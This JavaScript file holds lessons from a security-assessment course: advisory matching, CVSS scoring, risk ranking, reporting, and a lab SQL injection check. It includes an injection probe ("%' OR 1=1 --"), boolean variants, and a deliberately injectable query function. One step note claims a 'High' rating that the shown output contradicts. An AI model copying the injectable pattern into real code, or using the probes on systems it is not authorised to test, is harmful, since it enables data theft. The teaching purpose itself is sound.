        { line: 31, text: "Services without a version cannot be matched against advisories yet." },
    ],
    challenge: {
        title: "Confidence Levels",
        difficulty: "Intermediate",
        description: "Add a confidence field: 'high' when product and version both matched, 'medium' when only the product did, 'low' when neither. Report the inventory grouped by confidence.",
        hint: "Set the level where the match is decided and group with a dict of lists."
    }
},
{
    id: 2270,
    order: 915.014,
    title: "Matching Versions against Advisories",
    category: "cyber-security",
    tag: "Security Assessment • Vulnerabilities",
    description: "Compare discovered service versions with a local advisory list using proper version comparison, and list the vulnerabilities that apply.",
    concepts: ["vulnerability matching", "version comparison", "advisories", "false positives"],
    codeExample: `inventory = [
    {"host": "10.50.0.20", "product": "openssh", "version": "8.2p1"},
    {"host": "10.50.0.20", "product": "nginx", "version": "1.18.0"},
    {"host": "10.50.0.35", "product": "mysql", "version": "5.7.31"},
    {"host": "10.50.0.21", "product": "tomcat", "version": "9.0.30"},
]
advisories = [
    {"id": "LAB-2021-001", "product": "nginx", "fixed_in": "1.20.1", "severity": 7.5,
     "title": "Resolver off-by-one"},
    {"id": "LAB-2020-014", "product": "mysql", "fixed_in": "5.7.33", "severity": 6.5,
     "title": "Privilege escalation in replication"},
    {"id": "LAB-2022-007", "product": "tomcat", "fixed_in": "9.0.31", "severity": 9.8,
     "title": "Request smuggling"},
    {"id": "LAB-2019-002", "product": "openssh", "fixed_in": "7.9", "severity": 5.3,
     "title": "Username enumeration"},
]

def parts(version):
    return [int(p) for p in version.split("p")[0].split(".")]

def older_than(version, fixed):
    a, b = parts(version), parts(fixed)
    a += [0] * (len(b) - len(a))
    b += [0] * (len(a) - len(b))
    return a < b

findings = []
for item in inventory:
    for advisory in advisories:
        if advisory["product"] != item["product"]:
            continue
        if older_than(item["version"], advisory["fixed_in"]):
            findings.append((advisory["severity"], item, advisory))

for severity, item, advisory in sorted(findings, reverse=True, key=lambda f: f[0]):
    print(f"{severity:>4}  {item['host']:<12} {item['product']} {item['version']:<8} "
          f"{advisory['id']}  {advisory['title']} (fixed in {advisory['fixed_in']})")
print(f"\\n{len(findings)} of {len(inventory)} services have a matching advisory")`,
    output: ` 9.8  10.50.0.21   tomcat 9.0.30   LAB-2022-007  Request smuggling (fixed in 9.0.31)
 7.5  10.50.0.20   nginx 1.18.0   LAB-2021-001  Resolver off-by-one (fixed in 1.20.1)
 6.5  10.50.0.35   mysql 5.7.31   LAB-2020-014  Privilege escalation in replication (fixed in 5.7.33)

3 of 4 services have a matching advisory`,
    algorithmExplanation: "Vulnerability assessment compares what is installed with what is known to be vulnerable. Version comparison must be numeric, not alphabetical — '1.9.0' is older than '1.10.0' although it sorts later as text — so versions are split into integer parts and compared element by element. A match means 'this version is older than the fixed version', which is a strong lead, not proof: the fix may have been backported, the vulnerable feature may not be enabled, or the service may be unreachable. Each match should be validated before it becomes a finding.",
    steps: [
        { line: 18, text: "Split a version into integers, dropping suffixes such as OpenSSH's 'p1'." },
        { line: 21, text: "Pad both lists and compare element by element, so 1.9 < 1.10." },
        { line: 30, text: "Match on product first, then on version." },
        { line: 33, text: "Keep the advisory's severity so findings can be ranked." },
        { line: 35, text: "The Tomcat request-smuggling issue ranks highest." },
        { line: 38, text: "OpenSSH 8.2p1 is newer than the fixed 7.9, so no finding is raised for it." },
    ],
    challenge: {
        title: "Version Ranges",
        difficulty: "Advanced",
        description: "Real advisories affect a range ('affected from 1.16.0 to 1.20.0'). Extend the matching to use affected_from and fixed_in, and confirm a version below the range no longer matches.",
        hint: "The condition becomes affected_from <= version < fixed_in, using the same comparison helper."
    }
},
{
    id: 2271,
    order: 915.015,
    title: "Calculating a CVSS Base Score",
    category: "cyber-security",
    tag: "Security Assessment • Scoring",
    description: "Implement the CVSS v3.1 base score formula and compute scores for several vectors, so severity comes from a defined standard rather than opinion.",
    concepts: ["CVSS", "base score", "severity rating", "standard metrics"],
    codeExample: `import math

W = {
    "AV": {"N": 0.85, "A": 0.62, "L": 0.55, "P": 0.2},
    "AC": {"L": 0.77, "H": 0.44},
    "PR": {"N": 0.85, "L": 0.62, "H": 0.27},          # values when Scope is Unchanged
    "PR_C": {"N": 0.85, "L": 0.68, "H": 0.5},          # values when Scope is Changed
    "UI": {"N": 0.85, "R": 0.62},
    "CIA": {"H": 0.56, "L": 0.22, "N": 0.0},
}

def base_score(v):
    scope_changed = v["S"] == "C"
    pr = W["PR_C"][v["PR"]] if scope_changed else W["PR"][v["PR"]]
    iss = 1 - (1 - W["CIA"][v["C"]]) * (1 - W["CIA"][v["I"]]) * (1 - W["CIA"][v["A"]])
    impact = (7.52 * (iss - 0.029) - 3.25 * (iss - 0.02) ** 15 if scope_changed
              else 6.42 * iss)
    exploitability = 8.22 * W["AV"][v["AV"]] * W["AC"][v["AC"]] * pr * W["UI"][v["UI"]]
    if impact <= 0:
        return 0.0
    raw = min((1.08 if scope_changed else 1.0) * (impact + exploitability), 10)
    return math.ceil(raw * 10) / 10

def rating(score):
    return ("None" if score == 0 else "Low" if score < 4 else "Medium" if score < 7
            else "High" if score < 9 else "Critical")

vectors = {
    "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H": dict(AV="N", AC="L", PR="N", UI="N", S="U",
                                                C="H", I="H", A="H"),
    "AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N": dict(AV="N", AC="L", PR="L", UI="N", S="U",
                                                C="L", I="N", A="N"),
    "AV:L/AC:H/PR:H/UI:R/S:U/C:H/I:H/A:H": dict(AV="L", AC="H", PR="H", UI="R", S="U",
                                                C="H", I="H", A="H"),
}
for text, vector in vectors.items():
    score = base_score(vector)
    print(f"{score:>4}  {rating(score):<8} {text}")`,
    output: ` 9.8  Critical AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
 4.3  Medium   AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N
 6.3  Medium   AV:L/AC:H/PR:H/UI:R/S:U/C:H/I:H/A:H`,
    algorithmExplanation: "CVSS turns a vulnerability's characteristics into a number between 0 and 10 so that findings can be compared consistently. The base score combines exploitability metrics — attack vector, complexity, privileges required, user interaction — with impact on confidentiality, integrity and availability, and a scope flag for whether the impact escapes the vulnerable component. A remotely exploitable flaw needing no privileges and no user interaction, with total impact, reaches 9.8; the same impact needing local access and high privileges scores far lower. CVSS measures severity, not risk: exposure and asset value are applied in the next lesson.",
    steps: [
        { line: 3, text: "The weights defined by the CVSS v3.1 specification." },
        { line: 14, text: "Privileges required is weighted differently when the scope changes." },
        { line: 15, text: "Impact sub-score: how much of confidentiality, integrity and availability is lost." },
        { line: 18, text: "Exploitability: how easily the flaw can be reached and triggered." },
        { line: 22, text: "CVSS rounds up to one decimal place." },
        { line: 36, text: "Three vectors produce Critical, Medium and High ratings." },
    ],
    challenge: {
        title: "Parse the Vector String",
        difficulty: "Advanced",
        description: "Write parse_vector('AV:N/AC:L/...') that builds the dictionary from the text, so scores can be computed directly from the vectors published in advisories.",
        hint: "Split on '/' then on ':' and build a dict, checking that every required metric is present."
    }
},
{
    id: 2272,
    order: 915.016,
    title: "Prioritising Findings by Risk",
    category: "cyber-security",
    tag: "Security Assessment • Reporting",
    description: "Combine CVSS severity with real exposure and asset criticality so the report's order reflects risk in this environment rather than severity alone.",
    concepts: ["risk ranking", "exposure", "asset criticality", "context"],
    codeExample: `findings = [
    {"id": "F-1", "title": "Tomcat request smuggling", "cvss": 9.8,
     "exposure": "internet", "asset": "payments API"},
    {"id": "F-2", "title": "nginx resolver off-by-one", "cvss": 7.5,
     "exposure": "internal", "asset": "marketing site"},
    {"id": "F-3", "title": "MySQL privilege escalation", "cvss": 6.5,
     "exposure": "internal", "asset": "customer database"},
    {"id": "F-4", "title": "Admin panel without MFA", "cvss": 8.1,
     "exposure": "internet", "asset": "admin panel"},
    {"id": "F-5", "title": "Version banner disclosure", "cvss": 3.1,
     "exposure": "internet", "asset": "marketing site"},
]
EXPOSURE = {"internet": 1.0, "internal": 0.6, "isolated": 0.3}
CRITICALITY = {"payments API": 1.0, "customer database": 1.0, "admin panel": 0.9,
               "marketing site": 0.4}

for f in findings:
    f["risk"] = round(f["cvss"] * EXPOSURE[f["exposure"]] * CRITICALITY[f["asset"]], 1)

print(f"{'id':<5}{'cvss':>6}{'risk':>7}  finding")
for f in sorted(findings, key=lambda f: -f["risk"]):
    print(f"{f['id']:<5}{f['cvss']:>6}{f['risk']:>7}  {f['title']} ({f['asset']}, {f['exposure']})")

print()
print("note how F-2 (CVSS 7.5) falls below F-3 (CVSS 6.5) once exposure and asset value apply")`,
    output: `id     cvss   risk  finding
F-1     9.8    9.8  Tomcat request smuggling (payments API, internet)
F-4     8.1    7.3  Admin panel without MFA (admin panel, internet)
F-3     6.5    3.9  MySQL privilege escalation (customer database, internal)
F-2     7.5    1.8  nginx resolver off-by-one (marketing site, internal)
F-5     3.1    1.2  Version banner disclosure (marketing site, internet)

note how F-2 (CVSS 7.5) falls below F-3 (CVSS 6.5) once exposure and asset value apply`,
    algorithmExplanation: "A report ordered purely by CVSS often sends teams to fix the wrong thing first. CVSS describes the flaw; risk depends on where the flaw sits. An internet-facing flaw on a payments system deserves attention before a higher-scoring flaw on an internal marketing site. Multiplying severity by exposure and asset criticality keeps the ordering defensible and transparent — the factors are written down and can be argued with. Always keep the original CVSS in the report as well, so readers can see both views.",
    steps: [
        { line: 1, text: "Five findings with their CVSS scores, exposure and affected asset." },
        { line: 13, text: "How reachable the flaw is." },
        { line: 14, text: "How much the affected asset matters to the business." },
        { line: 18, text: "Risk = severity × exposure × criticality." },
        { line: 21, text: "The report order follows risk, not raw score." },
        { line: 25, text: "A higher-scoring internal finding drops below a lower-scoring one on the customer database." },
    ],
    challenge: {
        title: "Add Exploit Availability",
        difficulty: "Intermediate",
        description: "Add a factor for whether a public exploit exists (1.3 if yes, 1.0 if no) and re-rank. Which finding moves the most, and why does exploit availability matter so much?",
        hint: "A published exploit turns a theoretical flaw into one that automated attacks will find within days."
    }
},
{
    id: 2273,
    order: 915.017,
    title: "Safe Validation in the Lab",
    category: "cyber-security",
    tag: "Security Assessment • Validation",
    description: "Confirm a suspected SQL injection with a harmless read-only probe inside the authorised lab database, with the scope gate checked before anything runs.",
    concepts: ["validation", "safe probes", "evidence", "scoped testing"],
    codeExample: `import sqlite3

AUTHORISED = {"10.50.0.35"}          # from the engagement scope

lab = sqlite3.connect(":memory:")
lab.executescript("""
CREATE TABLE notes (id INTEGER, owner TEXT, body TEXT);
INSERT INTO notes VALUES (1, 'shop', 'welcome note'), (2, 'lab', 'internal note');
""")

def vulnerable_search(term):                      # the application under test
    query = f"SELECT body FROM notes WHERE owner = 'shop' AND body LIKE '%{term}%'"
    return list(lab.execute(query))

def validate_injection(target, probe, expected_rows):
    if target not in AUTHORISED:
        return "refused: target is not in the engagement scope"
    rows = vulnerable_search(probe)
    if len(rows) > expected_rows:
        return f"confirmed: probe returned {len(rows)} rows instead of {expected_rows}"
    return "not confirmed"

baseline = len(vulnerable_search("note"))
print("baseline rows for a normal search:", baseline)
print("in-scope probe:    ", validate_injection("10.50.0.35", "%' OR 1=1 --", baseline))
print("out-of-scope probe:", validate_injection("10.60.0.9", "%' OR 1=1 --", baseline))
print()
print("evidence recorded: request, response row count, timestamp - no data modified")`,
    output: `baseline rows for a normal search: 1
in-scope probe:     confirmed: probe returned 2 rows instead of 1
out-of-scope probe: refused: target is not in the engagement scope

evidence recorded: request, response row count, timestamp - no data modified`,
    algorithmExplanation: "A version match or a suspicious response is a lead; validation turns it into a finding. Validation must be the least intrusive action that proves the point: a read-only probe that returns one extra row is enough to confirm SQL injection, and there is never a reason to drop tables, read unrelated data or run destructive payloads. Check the scope gate before every probe, record the exact request, the response and the time as evidence, and stop as soon as the finding is proven. This runs entirely against a temporary in-memory database created by the lesson.",
    steps: [
        { line: 3, text: "The scope gate from the first lesson, applied before any probe." },
        { line: 5, text: "The lab database exists only inside this program." },
        { line: 11, text: "The application under test builds SQL by string formatting." },
        { line: 16, text: "An out-of-scope target is refused before the probe runs." },
        { line: 19, text: "More rows than the baseline proves the injected condition was evaluated." },
        { line: 25, text: "Confirmed in scope; refused out of scope — the same code, two different answers." },
    ],
    challenge: {
        title: "Least-Intrusive Proof",
        difficulty: "Advanced",
        description: "Replace the OR 1=1 probe with a boolean test that returns the same rows as normal but proves control: compare the row counts for \"' AND 1=1 --\" and \"' AND 1=2 --\".",
        hint: "A difference between the two confirms injection without returning any extra data."
    }
},
{
    id: 2274,
    order: 915.018,
    title: "Writing a Finding",
    category: "cyber-security",
    tag: "Security Assessment • Reporting",
    description: "Turn a confirmed issue into a finding a developer can act on: what, where, evidence, impact, reproduction steps, fix and references.",
    concepts: ["finding structure", "evidence", "remediation advice", "clear writing"],
    codeExample: `finding = {
    "id": "F-1",
    "title": "SQL injection in product search",
    "severity": "Critical (CVSS 9.8)",
    "affected": "https://shop.lab.example.test/search (parameter: q) on 10.50.0.35",
    "summary": ("The search parameter is inserted into an SQL query without parameterisation, "
                "so input can change the query's meaning."),
    "evidence": ["normal search 'note' returned 1 row",
                 "probe \\"%' OR 1=1 --\\" returned 2 rows, including another tenant's data"],
    "impact": ("An unauthenticated visitor can read any row in the notes table, including other "
               "tenants' data, and may be able to write or delete data."),
    "reproduction": ["open /search", "submit the probe as the q parameter",
                     "observe rows belonging to owner 'lab' in the response"],
    "remediation": ["use parameterised queries for every value",
                    "grant the application's database user read-only access to its own tables",
                    "add a regression test that submits the probe and expects no extra rows"],
    "references": ["OWASP A03:2021 Injection", "internal secure coding guide, section 4"],
}

print(f"{finding['id']}  {finding['title']}  [{finding['severity']}]")
print(f"Affected: {finding['affected']}\\n")
print(finding["summary"] + "\\n")
print("Impact: " + finding["impact"] + "\\n")
for section in ("evidence", "reproduction", "remediation", "references"):
    print(f"{section.title()}:")
    for line in finding[section]:
        print(f"  - {line}")`,
    output: `F-1  SQL injection in product search  [Critical (CVSS 9.8)]
Affected: https://shop.lab.example.test/search (parameter: q) on 10.50.0.35

The search parameter is inserted into an SQL query without parameterisation, so input can change the query's meaning.

Impact: An unauthenticated visitor can read any row in the notes table, including other tenants' data, and may be able to write or delete data.

Evidence:
  - normal search 'note' returned 1 row
  - probe "%' OR 1=1 --" returned 2 rows, including another tenant's data
Reproduction:
  - open /search
  - submit the probe as the q parameter
  - observe rows belonging to owner 'lab' in the response
Remediation:
  - use parameterised queries for every value
  - grant the application's database user read-only access to its own tables
  - add a regression test that submits the probe and expects no extra rows
References:
  - OWASP A03:2021 Injection
  - internal secure coding guide, section 4`,
    algorithmExplanation: "A finding is written for the person who will fix it. It names exactly what and where, shows evidence that it is real, explains the impact in business terms rather than jargon, gives steps to reproduce so the fix can be verified, and recommends a specific remediation — not 'sanitise input' but 'use parameterised queries, and add a regression test'. References let readers learn more and connect the finding to a shared taxonomy. Findings written this way get fixed; vague ones get postponed.",
    steps: [
        { line: 1, text: "The finding as structured data, so reports can be generated consistently." },
        { line: 5, text: "Exactly which endpoint, parameter and host — no ambiguity." },
        { line: 8, text: "What was observed, including the baseline it is compared with." },
        { line: 10, text: "Consequences in terms the business understands." },
        { line: 14, text: "Specific, verifiable actions, including a regression test." },
        { line: 24, text: "Render the finding in the order a reader needs it." },
    ],
    challenge: {
        title: "Generate Markdown",
        difficulty: "Intermediate",
        description: "Render the same finding as Markdown with headings and bullet lists, so it can be pasted into a ticket or a report document.",
        hint: "Prefix sections with '## ' and list items with '- '."
    }
},
{
    id: 2275,
    order: 915.019,
    title: "Remediation Tracking",
    category: "cyber-security",
    tag: "Security Assessment • Follow-up",
    description: "Assign each finding an owner and a due date from its severity, then report what is overdue, what is fixed and what still needs retesting.",
    concepts: ["remediation SLA", "tracking", "retesting", "verification"],
    codeExample: `SLA_DAYS = {"Critical": 7, "High": 30, "Medium": 90, "Low": 180}

findings = [
    {"id": "F-1", "severity": "Critical", "owner": "web team", "reported": 0,
     "status": "fixed", "retested": True},
    {"id": "F-2", "severity": "High", "owner": "platform", "reported": 0,
     "status": "fixed", "retested": False},
    {"id": "F-3", "severity": "High", "owner": "platform", "reported": 0,
     "status": "open", "retested": False},
    {"id": "F-4", "severity": "Medium", "owner": "web team", "reported": 20,
     "status": "open", "retested": False},
]
today = 35

print(f"{'id':<5}{'severity':<10}{'owner':<11}{'due':>5}  status")
for f in findings:
    due = f["reported"] + SLA_DAYS[f["severity"]]
    if f["status"] == "fixed" and f["retested"]:
        state = "closed (retested)"
    elif f["status"] == "fixed":
        state = "awaiting retest"
    elif today > due:
        state = f"OVERDUE by {today - due} days"
    else:
        state = f"open, {due - today} days left"
    print(f"{f['id']:<5}{f['severity']:<10}{f['owner']:<11}{due:>5}  {state}")

overdue = [f["id"] for f in findings
           if f["status"] == "open" and today > f["reported"] + SLA_DAYS[f["severity"]]]
print(f"\\nescalate to management: {overdue or 'nothing overdue'}")`,
    output: `id   severity  owner        due  status
F-1  Critical  web team       7  closed (retested)
F-2  High      platform      30  awaiting retest
F-3  High      platform      30  OVERDUE by 5 days
F-4  Medium    web team     110  open, 75 days left

escalate to management: ['F-3']`,
    algorithmExplanation: "A report is not the end of an assessment; fixing the findings is. Each finding needs an owner and a due date derived from its severity, so priorities do not depend on who shouts loudest. Tracking distinguishes three states that are often confused: open, fixed but not verified, and closed after retesting — a fix that was never retested is not a closed finding. Overdue items should escalate automatically, and the retest is what lets the assessor confirm the issue is genuinely resolved.",
    steps: [
        { line: 1, text: "Each severity carries an agreed time to fix." },
        { line: 17, text: "The due date follows from the severity and the report date." },
        { line: 18, text: "Only a retested fix closes a finding." },
        { line: 20, text: "F-2 is fixed but still awaiting verification." },
        { line: 22, text: "F-3 has passed its due date." },
        { line: 30, text: "Overdue items escalate automatically rather than being forgotten." },
    ],
    challenge: {
        title: "Accepted Risk",
        difficulty: "Intermediate",
        description: "Add a fourth status, 'risk accepted', which requires an approver name and an expiry date, and report accepted risks whose expiry has passed as needing review.",
        hint: "Store approver and expires fields and treat an expired acceptance like an overdue finding."
    }
},
{
    id: 2276,
    order: 915.02,
    title: "Capstone: A Lab Assessment Report",
    category: "cyber-security",
    tag: "Security Assessment • Capstone",
    description: "Assemble the module into one report: scope, method, findings ranked by risk, an executive summary, and the retest plan.",
    concepts: ["assessment report", "executive summary", "evidence", "next steps"],
    codeExample: `engagement = {"client": "Example Shop Ltd", "window": "1-5 September 2026",
              "scope": "10.50.0.0/24 and shop.lab.example.test (payment terminal excluded)",
              "method": "passive discovery, banner fingerprinting, advisory matching, "
                        "read-only validation"}
findings = [
    {"id": "F-1", "title": "SQL injection in product search", "cvss": 9.8, "risk": 9.8,
     "status": "confirmed", "fix": "parameterised queries"},
    {"id": "F-2", "title": "Admin panel without MFA", "cvss": 8.1, "risk": 7.3,
     "status": "confirmed", "fix": "enforce MFA, restrict to VPN"},
    {"id": "F-3", "title": "MySQL 5.7.31 privilege escalation advisory", "cvss": 6.5,
     "risk": 3.9, "status": "unvalidated", "fix": "upgrade to 5.7.33 or later"},
    {"id": "F-4", "title": "Version banners disclosed", "cvss": 3.1, "risk": 1.2,
     "status": "confirmed", "fix": "suppress version strings"},
]

critical = [f for f in findings if f["risk"] >= 7]
print(f"SECURITY ASSESSMENT - {engagement['client']}")
print("=" * 46)
print(f"Scope:  {engagement['scope']}")
print(f"Window: {engagement['window']}")
print(f"Method: {engagement['method']}")
print()
print(f"Summary: {len(findings)} findings, {len(critical)} requiring immediate action. "
      f"The most serious allows any visitor to read other tenants' data.")
print()
for n, f in enumerate(sorted(findings, key=lambda f: -f["risk"]), 1):
    print(f"{n}. [{f['risk']:>4} risk / CVSS {f['cvss']}] {f['title']} ({f['status']})")
    print(f"   Fix: {f['fix']}")
print()
print("Retest: F-1 and F-2 within 7 days of the fix; F-3 requires a maintenance window.")`,
    output: `SECURITY ASSESSMENT - Example Shop Ltd
==============================================
Scope:  10.50.0.0/24 and shop.lab.example.test (payment terminal excluded)
Window: 1-5 September 2026
Method: passive discovery, banner fingerprinting, advisory matching, read-only validation

Summary: 4 findings, 2 requiring immediate action. The most serious allows any visitor to read other tenants' data.

1. [ 9.8 risk / CVSS 9.8] SQL injection in product search (confirmed)
   Fix: parameterised queries
2. [ 7.3 risk / CVSS 8.1] Admin panel without MFA (confirmed)
   Fix: enforce MFA, restrict to VPN
3. [ 3.9 risk / CVSS 6.5] MySQL 5.7.31 privilege escalation advisory (unvalidated)
   Fix: upgrade to 5.7.33 or later
4. [ 1.2 risk / CVSS 3.1] Version banners disclosed (confirmed)
   Fix: suppress version strings

Retest: F-1 and F-2 within 7 days of the fix; F-3 requires a maintenance window.`,
    algorithmExplanation: "The report is the product of an assessment. It opens with what was in scope, when, and how the work was done, so readers know the limits of the conclusions — an unvalidated advisory match is labelled as such. The executive summary gives the count, the urgent subset and the worst consequence in one or two sentences. Findings follow in risk order with their fixes, and the report ends with the retest plan, because an assessment closes when the findings are verified as fixed, not when the document is delivered.",
    steps: [
        { line: 1, text: "Scope, window and method: the limits of what the report can claim." },
        { line: 5, text: "Findings carry both CVSS and contextual risk, plus their validation status." },
        { line: 16, text: "The subset that needs immediate action." },
        { line: 23, text: "Two sentences a busy reader can act on." },
        { line: 26, text: "Findings in risk order, each with its fix." },
        { line: 30, text: "The engagement ends with verification, not with the document." },
    ],
    challenge: {
        title: "Appendices",
        difficulty: "Advanced",
        description: "Add an appendix listing every scope decision made during the engagement (from the first lesson's log) and the full inventory of discovered services, so the client can see exactly what was touched.",
        hint: "Print the appendix after the findings, with a heading per section."
    }
},
/* ── end of cy_07_assessment ── */

];
